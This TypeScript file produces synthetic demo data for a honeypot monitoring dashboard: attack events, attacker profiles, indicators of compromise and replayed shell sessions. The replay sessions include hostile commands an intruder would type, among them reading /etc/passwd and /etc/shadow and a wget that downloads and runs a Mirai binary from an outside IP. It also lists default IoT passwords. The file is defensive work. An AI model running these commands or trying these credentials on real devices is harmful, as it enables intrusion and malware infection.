import type {
  AttackEvent,
  Attacker,
  DecoyHealth,
  DecoyId,
  HourBucket,
  Ioc,
  PipelineStage,
  ReplaySession,
  Severity,
} from './types'

/* ------------------------------------------------------------------ *
 * Demo data. Used until the Phase 4 API exists (or when it is down).
 * Everything here is synthetic lab traffic — no captured real data.
 * ------------------------------------------------------------------ */

function mulberry32(seed: number) {
  let a = seed
  return () => {
    a |= 0
    a = (a + 0x6d2b79f5) | 0
    let t = Math.imul(a ^ (a >>> 15), 1 | a)
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296
  }
}

const rand = mulberry32(0x5ec0de)
const pick = <T,>(xs: T[]): T => xs[Math.floor(rand() * xs.length)]
const between = (a: number, b: number) => Math.floor(a + rand() * (b - a + 1))

const ATTACKER_POOL: Array<{ ip: string; country: string; asn: string; tags: string[] }> = [
  { ip: '45.155.205.233', country: 'RU', asn: 'AS49505 Selectel', tags: ['bruteforce', 'known-bad'] },
  { ip: '185.220.101.47', country: 'DE', asn: 'AS205100 F3 Netze', tags: ['tor-exit'] },
  { ip: '89.248.165.74', country: 'NL', asn: 'AS202425 IP Volume', tags: ['mass-scanner'] },
  { ip: '141.98.10.181', country: 'LT', asn: 'AS210644 McHost', tags: ['mirai', 'c2-probe'] },
  { ip: '193.32.162.91', country: 'SE', asn: 'AS204601 Zenlayer', tags: ['mqtt-probe'] },
  { ip: '167.94.138.126', country: 'US', asn: 'AS398324 Censys', tags: ['researcher'] },
  { ip: '71.6.199.23', country: 'US', asn: 'AS10439 CariNet', tags: ['mass-scanner'] },
  { ip: '103.145.13.82', country: 'SG', asn: 'AS135377 UCLOUD', tags: ['modbus-scan'] },
  { ip: '159.223.98.12', country: 'IN', asn: 'AS14061 DigitalOcean', tags: ['credential-stuffing'] },
  { ip: '20.65.132.44', country: 'IE', asn: 'AS8075 Microsoft', tags: ['research-cloud'] },
  { ip: '92.63.197.87', country: 'RU', asn: 'AS41665 Smart Telecom', tags: ['telnet-bot'] },
  { ip: '5.188.206.14', country: 'RU', asn: 'AS49505 Selectel', tags: ['known-bad'] },
  { ip: '192.168.10.77', country: 'LAB', asn: 'lab VLAN', tags: ['red-team', 'authorised'] },
  { ip: '192.168.10.42', country: 'LAB', asn: 'lab VLAN', tags: ['red-team', 'authorised'] },
]

type Template = {
  decoy: DecoyId
  type: string
  service: string
  proto: 'tcp' | 'udp'
  port: number
  severity: Severity
  message: (u: string, p: string) => string
  needsCreds?: boolean
  command?: string
}

const USERNAMES = ['admin', 'root', 'support', 'user', 'pi', 'ubnt', 'guest', 'operator']
const PASSWORDS = ['admin', '12345', 'vizxv', 'root', 'password', 'xc3511', '12345678', 'support']

const TEMPLATES: Template[] = [
  {
    decoy: 'cowrie',
    type: 'ssh.client.version',
    service: 'ssh',
    proto: 'tcp',
    port: 22,
    severity: 'low',
    message: () => 'SSH client banner "SSH-2.0-libssh_0.9.6"',
  },
  {
    decoy: 'cowrie',
    type: 'ssh.login.failed',
    service: 'ssh',
    proto: 'tcp',
    port: 22,
    severity: 'medium',
    needsCreds: true,
    message: (u, p) => `Login failed for ${u}:${p}`,
  },
  {
    decoy: 'cowrie',
    type: 'ssh.login.success',
    service: 'ssh',
    proto: 'tcp',
    port: 22,
    severity: 'critical',
    needsCreds: true,
    message: (u, p) => `Weak credential accepted ${u}:${p} — shell opened`,
  },
  {
    decoy: 'cowrie',
    type: 'telnet.login.failed',
    service: 'telnet',
    proto: 'tcp',
    port: 23,
    severity: 'medium',
    needsCreds: true,
    message: (u, p) => `Telnet login attempt ${u}:${p}`,
  },
  {
    decoy: 'cowrie',
    type: 'command.input',
    service: 'ssh',
    proto: 'tcp',
    port: 22,
    severity: 'high',
    message: () => 'Attacker ran a shell command',
    command: 'uname -a; cat /etc/passwd',
  },
  {
    decoy: 'conpot',
    type: 'modbus.read',
    service: 'modbus',
    proto: 'tcp',
    port: 502,
    severity: 'low',
    message: () => 'Read holding registers 0..4 (unit 1, fn 3)',
  },
  {
    decoy: 'conpot',
    type: 'modbus.write',
    service: 'modbus',
    proto: 'tcp',
    port: 502,
    severity: 'high',
    message: () => 'Write single register 1 = 0 (unit 1, fn 6)',
  },
  {
    decoy: 'conpot',
    type: 's7.comm',
    service: 's7comm',
    proto: 'tcp',
    port: 102,
    severity: 'medium',
    message: () => 'COTP connection request, TSAP 01.00 / 01.02',
  },
  {
    decoy: 'conpot',
    type: 'snmp.get',
    service: 'snmp',
    proto: 'udp',
    port: 161,
    severity: 'low',
    message: () => 'SNMP GetRequest 1.3.6.1.2.1.1.1.0 community "public"',
  },
  {
    decoy: 'mosquitto',
    type: 'mqtt.connect',
    service: 'mqtt',
    proto: 'tcp',
    port: 1883,
    severity: 'low',
    message: () => 'MQTT CONNECT clientId "mqtt-explorer" cleanSession=1',
  },
  {
    decoy: 'mosquitto',
    type: 'mqtt.subscribe',
    service: 'mqtt',
    proto: 'tcp',
    port: 1883,
    severity: 'medium',
    message: () => 'SUBSCRIBE plant/# (wildcard over the whole tree)',
  },
  {
    decoy: 'opencanary',
    type: 'http.login',
    service: 'http',
    proto: 'tcp',
    port: 80,
    severity: 'high',
    needsCreds: true,
    message: (u) => `POST /login.cgi user=${u} — camera admin login`,
  },
  {
    decoy: 'opencanary',
    type: 'ftp.login',
    service: 'ftp',
    proto: 'tcp',
    port: 21,
    severity: 'medium',
    needsCreds: true,
    message: (u, p) => `FTP USER ${u} / PASS ${p}`,
  },
  {
    decoy: 'opencanary',
    type: 'http.proxy',
    service: 'http',
    proto: 'tcp',
    port: 8080,
    severity: 'medium',
    message: () => 'Proxy CONNECT cdn.example.net:443',
  },
]

const scoreFor = (s: Severity) =>
  s === 'critical' ? between(90, 99) : s === 'high' ? between(60, 89) : s === 'medium' ? between(30, 59) : between(5, 29)

let seq = 0
const nextId = () => `evt-${(++seq).toString(36).padStart(5, '0')}`

function makeEvent(tsMs: number, tpl: Template, who: (typeof ATTACKER_POOL)[number]): AttackEvent {
  const user = pick(USERNAMES)
  const pass = pick(PASSWORDS)
  return {
    id: nextId(),
    ts: new Date(tsMs).toISOString(),
    decoy: tpl.decoy,
    service: tpl.service,
    proto: tpl.proto,
    srcIp: who.ip,
    srcPort: between(32768, 61000),
    dstPort: tpl.port,
    type: tpl.type,
    severity: tpl.severity,
    score: scoreFor(tpl.severity),
    message: tpl.message(user, pass),
    country: who.country,
    username: tpl.needsCreds ? user : undefined,
    password: tpl.needsCreds ? pass : undefined,
    command: tpl.command,
  }
}

const weightedTemplate = (): Template => {
  // Scanners dominate real honeypot traffic; keep the mix believable.
  const r = rand()
  if (r < 0.34) return pick(TEMPLATES.filter((t) => t.severity === 'low'))
  if (r < 0.72) return pick(TEMPLATES.filter((t) => t.severity === 'medium'))
  if (r < 0.94) return pick(TEMPLATES.filter((t) => t.severity === 'high'))
  return pick(TEMPLATES.filter((t) => t.severity === 'critical'))
}

let _events: AttackEvent[] | null = null

export function demoEvents(): AttackEvent[] {
  if (_events) return _events
  const now = Date.now()
  const out: AttackEvent[] = []
  for (let i = 0; i < 460; i += 1) {
    const ageMs = Math.floor(rand() * 24 * 3600 * 1000)
    out.push(makeEvent(now - ageMs, weightedTemplate(), pick(ATTACKER_POOL)))
  }
  out.sort((a, b) => (a.ts < b.ts ? 1 : -1))
  _events = out
  return out
}

export function nextLiveEvent(): AttackEvent {
  return makeEvent(Date.now(), weightedTemplate(), pick(ATTACKER_POOL))
}

export function demoAttackers(): Attacker[] {
  const events = demoEvents()
  const byIp = new Map<string, AttackEvent[]>()
  for (const e of events) {
    const list = byIp.get(e.srcIp) ?? []
    list.push(e)
    byIp.set(e.srcIp, list)
  }

  const rows: Attacker[] = []
  for (const [ip, list] of byIp) {
    const who = ATTACKER_POOL.find((a) => a.ip === ip) ?? ATTACKER_POOL[0]
    const decoys = [...new Set(list.map((e) => e.decoy))]
    const criticalCount = list.filter((e) => e.severity === 'critical').length
    const series = new Array(24).fill(0) as number[]
    const now = Date.now()
    for (const e of list) {
      const hoursAgo = Math.floor((now - new Date(e.ts).getTime()) / 3_600_000)
      const idx = 23 - Math.min(23, Math.max(0, hoursAgo))
      series[idx] += 1
    }
    rows.push({
      ip,
      country: who.country,
      asn: who.asn,
      score: Math.min(
        99,
        28 + criticalCount * 6 + decoys.length * 7 + Math.min(18, Math.round(list.length / 8)),
      ),
      events: list.length,
      sessions: list.filter((e) => e.type === 'ssh.login.success' || e.type === 'telnet.login.failed').length,
      decoys,
      firstSeen: list[list.length - 1].ts,
      lastSeen: list[0].ts,
      tags: who.tags,
      series,
    })
  }
  return rows.sort((a, b) => b.score - a.score || b.events - a.events)
}

export function hourlyBuckets(events: AttackEvent[]): HourBucket[] {
  const now = new Date()
  const buckets: HourBucket[] = []
  for (let i = 23; i >= 0; i -= 1) {
    const d = new Date(now.getTime() - i * 3_600_000)
    buckets.push({
      t: `${String(d.getHours()).padStart(2, '0')}:00`,
      low: 0,
      medium: 0,
      high: 0,
      critical: 0,
    })
  }
  for (const e of events) {
    const ageH = Math.floor((now.getTime() - new Date(e.ts).getTime()) / 3_600_000)
    if (ageH < 0 || ageH > 23) continue
    buckets[23 - ageH][e.severity] += 1
  }
  return buckets
}

export function demoIocs(): Ioc[] {
  const events = demoEvents()
  const now = Date.now()
  const out: Ioc[] = []
  const seen = new Set<string>()

  const push = (ioc: Omit<Ioc, 'id'>) => {
    if (seen.has(`${ioc.type}:${ioc.value}`)) return
    seen.add(`${ioc.type}:${ioc.value}`)
    out.push({ ...ioc, id: `ioc-${out.length + 1}` })
  }

  for (const e of events.slice(0, 120)) {
    push({
      type: 'ip',
      value: e.srcIp,
      confidence: Math.min(98, 55 + Math.round(e.score / 4)),
      source: e.decoy,
      firstSeen: new Date(now - 26 * 3_600_000).toISOString(),
      lastSeen: e.ts,
      tags: [e.type, e.country].filter(Boolean),
      exported: e.score >= 90,
    })
  }

  push({
    type: 'domain',
    value: 'cdn-update.example.net',
    confidence: 88,
    source: 'cowrie',
    firstSeen: new Date(now - 9 * 3_600_000).toISOString(),
    lastSeen: new Date(now - 40 * 60_000).toISOString(),
    tags: ['wget', 'payload-host'],
    exported: false,
  })
  push({
    type: 'url',
    value: 'http://45.155.205.233/bins/mirai.arm7',
    confidence: 95,
    source: 'cowrie',
    firstSeen: new Date(now - 6 * 3_600_000).toISOString(),
    lastSeen: new Date(now - 25 * 60_000).toISOString(),
    tags: ['malware-download', 'mirai'],
    exported: true,
  })
  push({
    type: 'sha256',
    value: '9f2c1e77b0a4d6c3e58f1a2b7d4c9e0f3a6b8d1c5e7f2a4b6c8d0e1f3a5b7c9d',
    confidence: 91,
    source: 'opencanary',
    firstSeen: new Date(now - 3 * 3_600_000).toISOString(),
    lastSeen: new Date(now - 18 * 60_000).toISOString(),
    tags: ['dropped-file', 'never-executed'],
    exported: false,
  })

  return out
}

export function demoSessions(): ReplaySession[] {
  const now = Date.now()
  const mk = (offsetMin: number, commands: Array<[string, string]>): ReplaySession => ({
    id: `sess-${offsetMin}`,
    decoy: 'cowrie',
    srcIp: offsetMin % 2 ? '45.155.205.233' : '92.63.197.87',
    start: new Date(now - offsetMin * 60_000).toISOString(),
    durationS: 30 + (offsetMin % 7) * 23,
    commands: commands.map(([input, output], i) => ({
      ts: new Date(now - offsetMin * 60_000 + i * 7_000).toISOString(),
      input,
      output,
    })),
  })

  return [
    mk(4, [
      ['uname -a', 'Linux ipcam-gw-04 5.10.63-v7l+ #1496 SMP armv7l GNU/Linux'],
      ['id', 'uid=0(root) gid=0(root) groups=0(root)'],
      ['cat /etc/passwd | head -3', 'root:x:0:0:root:/root:/bin/sh\ndaemon:x:1:1:daemon:/usr/sbin:/bin/false\nbin:x:2:2:bin:/bin:/bin/false'],
      ['ls /mnt/mtd', 'config.bin  ipcam.sh  log.txt  snapshot.jpg'],
      ['wget http://45.155.205.233/bins/mirai.arm7', 'Connecting to 45.155.205.233:80... connected.\nSaving to: mirai.arm7'],
      ['chmod +x mirai.arm7 && ./mirai.arm7', 'sh: ./mirai.arm7: Permission denied'],
    ]),
    mk(11, [
      ['cat /proc/cpuinfo | grep model', 'model name : ARMv7 Processor rev 3 (v7l)'],
      ['mount', '/dev/root on / type squashfs (ro,relatime)'],
      ['ps', 'PID USER TIME COMMAND\n  1 root 0:01 init\n 84 root 0:00 telnetd'],
    ]),
    mk(23, [
      ['busybox', 'BusyBox v1.31.1 (2023-08-14) multi-call binary.'],
      ['cat /etc/shadow', 'root:$1$xyz$abcdefghijklmnop:19000:0:99999:7:::'],
      ['rm -rf /tmp/*', ''],
    ]),
    mk(41, [
      ['echo test > /tmp/x', ''],
      ['ls -la /tmp', '-rw-r--r-- 1 root root 5 x'],
    ]),
  ]
}

export function demoHealth(): DecoyHealth[] {
  return [
    { id: 'cowrie', status: 'healthy', uptimePct: 99.9, eventsPerMin: 12.4, logLagS: 1, cpuPct: 7, memMb: 118, version: '3.1.10' },
    { id: 'conpot', status: 'healthy', uptimePct: 99.7, eventsPerMin: 4.1, logLagS: 1, cpuPct: 4, memMb: 96, version: '1.0.0' },
    { id: 'mosquitto', status: 'healthy', uptimePct: 100, eventsPerMin: 2.8, logLagS: 2, cpuPct: 2, memMb: 41, version: '2.0.23' },
    { id: 'opencanary', status: 'degraded', uptimePct: 97.2, eventsPerMin: 6.6, logLagS: 38, cpuPct: 11, memMb: 154, version: '0.9.10' },
    { id: 'camera', status: 'healthy', uptimePct: 100, eventsPerMin: 1.9, logLagS: 1, cpuPct: 3, memMb: 22, version: '9.80.3.5' },
    { id: 'switch', status: 'healthy', uptimePct: 100, eventsPerMin: 0.7, logLagS: 1, cpuPct: 2, memMb: 19, version: '6.0.1.20' },
    { id: 'router', status: 'healthy', uptimePct: 100, eventsPerMin: 0.4, logLagS: 2, cpuPct: 2, memMb: 19, version: '1.0.03.21' },
  ]
}

export function demoPipeline(): PipelineStage[] {
  return [
    { name: 'Collector', state: 'idle', detail: 'Phase 2 — not built' },
    { name: 'SQLite (WAL)', state: 'idle', detail: 'Phase 2 — not built' },
    { name: 'Rule engine', state: 'ok', detail: '30 rules, per-event evaluation' },
    { name: 'API + WebSocket', state: 'ok', detail: '/api + /ws live' },
    { name: 'Local LLM', state: 'ok', detail: 'qwen2.5:1.5b on host' },
    { name: 'EDR pull API', state: 'ok', detail: '/api/edr/detections' },
  ]
}
